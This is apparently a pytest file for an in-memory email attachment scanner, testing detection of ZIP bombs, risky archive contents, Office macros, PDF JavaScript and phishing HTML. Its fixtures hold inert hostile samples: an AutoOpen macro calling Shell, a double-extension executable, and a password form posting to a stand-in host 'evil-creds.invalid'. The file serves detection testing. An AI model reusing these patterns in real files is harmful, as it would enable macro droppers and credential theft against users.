"""Unit tests for Module 07 deep in-memory inspection (ZIP bomb guard, macros, PDF, HTML, no disk/exec)."""

from __future__ import annotations

import builtins
import io
import subprocess
import tempfile
import zipfile

from app.attachments import AttachmentInspector, inspect_attachment_bytes, inspect_zip_in_memory


def _make_zip(entries: dict[str, bytes], *, compress: int = zipfile.ZIP_DEFLATED) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=compress) as zf:
        for name, data in entries.items():
            zf.writestr(name, data)
    return buf.getvalue()


def test_zip_bomb_guard_blocks_high_ratio_and_excess_entries():
    # High compression ratio ZIP (2 MB of zeroes compressed into a few KB)
    bomb_zip = _make_zip({"zeros.bin": b"\x00" * (2 * 1024 * 1024)})
    report = inspect_zip_in_memory(
        bomb_zip,
        max_entries=50,
        max_uncompressed_bytes=10 * 1024 * 1024,
        max_ratio=20.0,
    )
    assert report.is_zip is True
    assert report.valid_zip is True
    assert report.bomb_detected is True
    assert any("compression_ratio_exceeded" in r for r in report.bomb_reasons)

    # Excess entry count guard
    many_entries = _make_zip({f"f_{i}.txt": b"hi" for i in range(15)})
    entry_report = inspect_zip_in_memory(many_entries, max_entries=10)
    assert entry_report.bomb_detected is True
    assert any("entry_count_exceeded" in r for r in entry_report.bomb_reasons)


def test_zip_detects_risky_inner_executable_and_nested_zip():
    inner_zip = _make_zip({"dropper.bat": b"@echo off"})
    outer_zip = _make_zip(
        {
            "readme.txt": b"safe",
            "invoice.pdf.exe": b"MZ\x90\x00inert",
            "nested.zip": inner_zip,
        }
    )
    result = inspect_attachment_bytes(outer_zip, filename="bundle.zip", declared_content_type="application/zip")
    att = result.attachments[0]
    assert att.zip_report is not None
    assert "invoice.pdf.exe" in att.zip_report.risky_inner_files
    assert "nested.zip" in att.zip_report.nested_archives
    assert "zip_contains_risky_files" in att.risk_flags
    assert att.risk_level == "HIGH"


def test_ooxml_and_ole2_macro_detection_in_memory():
    docm = _make_zip(
        {
            "[Content_Types].xml": b"<Types/>",
            "word/document.xml": b"<w:document/>",
            "word/vbaProject.bin": b"VBA\x00Sub AutoOpen()\nShell(\"calc\")\nEnd Sub",
        }
    )
    docm_res = inspect_attachment_bytes(
        docm,
        filename="remittance.docm",
        declared_content_type="application/vnd.ms-word.document.macroEnabled.12",
    )
    att = docm_res.attachments[0]
    assert att.macro_report is not None
    assert att.macro_report.has_macros is True
    assert "AutoOpen" in att.macro_report.auto_exec_triggers
    assert "Shell" in att.macro_report.suspicious_keywords
    assert docm_res.macro_count == 1
    assert any(f.finding_type == "office_macro_detected" for f in docm_res.findings)

    # OLE2 binary header + VBA stream marker
    ole2 = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64 + b"_VBA_PROJECT_CUR Workbook_Open CreateObject"
    ole_res = inspect_attachment_bytes(ole2, filename="ledger.xls")
    assert ole_res.macro_count == 1
    assert ole_res.attachments[0].risk_level == "HIGH"


def test_pdf_and_html_static_inspection_defangs_urls():
    pdf_bytes = b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (x) >> /EmbeddedFile 2 0 R >>\n%%EOF"
    pdf_res = inspect_attachment_bytes(pdf_bytes, filename="invoice.pdf", declared_content_type="application/pdf")
    pdf_att = pdf_res.attachments[0]
    assert pdf_att.pdf_report is not None
    assert pdf_att.pdf_report.has_javascript is True
    assert pdf_att.pdf_report.has_open_action is True
    assert pdf_att.pdf_report.has_embedded_files is True
    assert pdf_att.risk_level == "HIGH"

    html_bytes = (
        b"<html><body>"
        b"<form action='https://evil-creds.invalid/post'><input type='password'/></form>"
        b"<script>eval(atob('aW5lcnQ='));</script>"
        b"</body></html>"
    )
    html_res = inspect_attachment_bytes(html_bytes, filename="doc.html", declared_content_type="text/html")
    html_att = html_res.attachments[0]
    assert html_att.html_report is not None
    assert html_att.html_report.has_script is True
    assert html_att.html_report.has_form is True
    assert html_att.html_report.has_obfuscation is True
    assert html_att.html_report.defanged_urls == ["hxxps://evil-creds[.]invalid/post"]


def test_never_executes_or_writes_temp_files(monkeypatch):
    def _deny_exec(*_args, **_kwargs):
        raise AssertionError("Execution is strictly forbidden during Module 07 inspection!")

    def _deny_temp(*_args, **_kwargs):
        raise AssertionError("Disk temp file creation is forbidden during Module 07 inspection!")

    monkeypatch.setattr(subprocess, "Popen", _deny_exec)
    monkeypatch.setattr(subprocess, "run", _deny_exec)
    monkeypatch.setattr(tempfile, "mkstemp", _deny_temp)
    monkeypatch.setattr(tempfile, "NamedTemporaryFile", _deny_temp)

    real_open = builtins.open

    def _deny_write_open(file, mode="r", *args, **kwargs):
        if any(m in mode for m in ("w", "a", "x", "+")):
            raise AssertionError(f"Disk write forbidden during Module 07 inspection: {file}")
        return real_open(file, mode, *args, **kwargs)

    monkeypatch.setattr(builtins, "open", _deny_write_open)

    docm = _make_zip({"word/document.xml": b"<w:document/>", "word/vbaProject.bin": b"AutoOpen"})
    res = AttachmentInspector().inspect_bytes(docm, filename="test.docm")
    assert res.executed is False
    assert res.written_to_disk is False
    assert res.macro_count == 1
